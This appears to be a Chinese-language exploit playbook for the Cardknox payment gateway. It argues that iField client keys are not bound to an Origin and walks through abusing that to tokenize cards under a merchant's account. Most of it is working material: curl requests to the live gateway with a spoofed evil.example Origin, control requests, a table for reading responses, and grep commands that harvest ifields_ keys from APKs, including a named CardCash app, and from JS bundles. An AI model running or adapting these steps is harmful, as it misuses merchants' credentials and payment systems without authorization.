# Cardknox iField 客户端密钥未绑定 Origin → 代商户 cc:save 令牌化

## 0. 事实与边界
- 端点：`POST https://x1.cardknox.com/gateway`（form-urlencoded）
- 密钥：`xKey=<CARDKNOX_IFIELD_KEY>`，形如 `ifields_<商户/环境标识><24 位 hex>`，共 44 字符。
  来源：Android APK `classes.dex` → `BuildConfig.CARDKNOX_IFIELD_KEY`（本次样本为 CardCash Android v3.5.4 的静态常量）。
  同类密钥也可能出现在：前端 bundle、`strings.xml`、Flutter `libapp.so`、iOS `Info.plist`/Mach-O 常量段、CI 变量。
- 网关不校验 Origin / Referer：浏览器内与纯服务端行为一致。
- 本条目只覆盖 `cc:save`（令牌化）。未验证扣款/退款/查询类命令，也不产生订单、兑换凭证或账户余额。

## 1. 前置条件
1. 拿到某商户的 iField xKey（客户端逆向 / 前端 chunk / 反编译 APK 均可，零登录）。
2. 出网可达 `x1.cardknox.com:443`。本机有系统代理时先 `--noproxy '*'` 直连对照。

## 2. 基线：确认端点在、且允许的 method
```bash
curl -s -o /dev/null -D - -X OPTIONS https://x1.cardknox.com/gateway \
  --noproxy '*'
# 期望：HTTP/2 200，allow: OPTIONS,TRACE,GET,HEAD,POST
# 注意：没有 access-control-allow-origin 回显 ≠ 不能被滥用，服务端直调不受 CORS 约束
```

## 3. 主验证：跨 Origin 令牌化（应 Approved）
```bash
KEY='<CARDKNOX_IFIELD_KEY>'   # ifields_xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx

curl -sS --noproxy '*' -X POST https://x1.cardknox.com/gateway \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Origin: https://evil.example' \
  -H 'Referer: https://evil.example/pay' \
  --data-urlencode "xKey=$KEY" \
  --data-urlencode 'xCommand=cc:save' \
  --data-urlencode 'xVersion=4.5.0' \
  --data-urlencode 'xSoftwareName=probe' \
  --data-urlencode 'xSoftwareVersion=1.0' \
  --data-urlencode 'xCardNum=4111111111111111' \
  --data-urlencode 'xExp=1230'
```
命中回显（实测）：
```
xResult=A&xStatus=Approved&xErrorCode=00000
xMaskedCardNumber=411111xxxxxx1111&xCardType=Visa
xToken=<REDACTED>
xMID=<商户 MID>&xTID=<终端号>&xEntryMethod=Keyed
```

## 4. 对照：证明「不是浏览器/CORS 在管事」
完全去掉 Origin/Referer，模拟服务端直调，换一张 Luhn 合法的测试卡号：
```bash
curl -sS --noproxy '*' -X POST https://x1.cardknox.com/gateway \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "xKey=$KEY" \
  --data-urlencode 'xCommand=cc:save' \
  --data-urlencode 'xVersion=4.5.0' \
  --data-urlencode 'xSoftwareName=probe' \
  --data-urlencode 'xSoftwareVersion=1.0' \
  --data-urlencode 'xCardNum=4242424242424242' \
  --data-urlencode 'xExp=1230'
# 期望：同样 xResult=A / Approved，并发放一枚新的 xToken（与上一枚不同）
```

## 5. 双阴性对照（缺了这两步就无法定性）
```bash
# 5.1 假密钥 → 证明 Approved 来自商户真密钥，而不是网关对任何人放行
curl -sS --noproxy '*' -X POST https://x1.cardknox.com/gateway \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'xKey=ifields_bogus000000000000000000000000000' \
  --data-urlencode 'xCommand=cc:save' \
  --data-urlencode 'xCardNum=4111111111111111' --data-urlencode 'xExp=1230'
# 期望：xResult=E&xError=Specified Key Not Found&xErrorCode=01208

# 5.2 真密钥 + Luhn 非法卡号 → 证明令牌化不是空转 mock
curl -sS --noproxy '*' -X POST https://x1.cardknox.com/gateway \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "xKey=$KEY" \
  --data-urlencode 'xCommand=cc:save' \
  --data-urlencode 'xCardNum=4111111111111112' --data-urlencode 'xExp=1230'
# 期望：xResult=E&xError=Invalid Card&xErrorCode=01479
```

## 6. 判据速查
| 回显 | 结论 |
|---|---|
| `xResult=A` + `xStatus=Approved` + `xToken=` | 密钥有效、来源未绑定、令牌已归属该商户 |
| `xResult=E` / `Specified Key Not Found` / `01208` | xKey 错误或已吊销（换密钥，别再试卡） |
| `xResult=E` / `Invalid Card` / `01479` | 卡号 Luhn 或有效期非法，密钥本身没问题 |
| 5xx / 超时 / Cloudflare 页 | 出口 IP 被风控或走了系统代理，加 `--noproxy '*'` 直连复测 |

## 7. 失败常见原因
1. 提交格式错：网关只吃 `application/x-www-form-urlencoded` 表单体，JSON 会报参数缺失。
2. 把 Luhn 失败(01479)误判成密钥失效，导致换密钥白费时间——先跑 5.1 / 5.2 双对照再下结论。
3. 拿到的 xKey 是 iField 的通用/演示 key，未绑定目标商户：回包里的 `xMID`/`xTID` 不是目标商户号即为无效命中。
4. 浏览器侧测试被 CORS 拦在 `fetch` 层：换服务端直调，不要因浏览器报错就放弃。
5. 密钥已随 App 版本轮换：以最新版 APK 重新提取，别用历史版本 key。

## 8. 提取侧参考（密钥怎么来）
```bash
# APK 静态常量：解包后直接在 dex 里捞前缀
unzip -o app.apk 'classes*.dex' -d apk_out
strings apk_out/classes*.dex | grep -oE 'ifields_[A-Za-z0-9]{8,64}' | sort -u
# 前端 bundle
curl -s https://<target>/app.<hash>.js | grep -oE 'ifields_[A-Za-z0-9]{8,64}'
```
命中后按 §2→§3→§5 顺序走一遍：只有「Approved」+「01208」+「01479」三个回显同时出现，才算这条链在目标上成立。